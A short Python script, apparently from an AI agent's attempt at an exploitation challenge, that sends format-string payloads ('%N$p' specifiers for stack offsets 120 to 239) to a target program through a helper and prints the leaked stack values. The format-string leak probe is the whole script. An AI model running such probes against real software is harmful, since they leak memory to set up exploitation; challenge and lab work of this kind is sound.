#!/usr/bin/env python3
import sys

sys.path.insert(0, "/work/solve/attempt-codex-01")
from payload_runner import run_payload

print("=== NONCE:SHORT-STACK-MAP-168-CODEX-01 ===")
for start in range(120, 231, 10):
    payload = ".".join(f"%{i}$p" for i in range(start, start + 10)).encode()
    rc, out, err = run_payload(payload)
    print(f"=== {start}-{start+9} rc={rc} ===")
    print(out.decode("latin-1", "replace"))
    if err:
        print("ERR", err.decode("latin-1", "replace"))
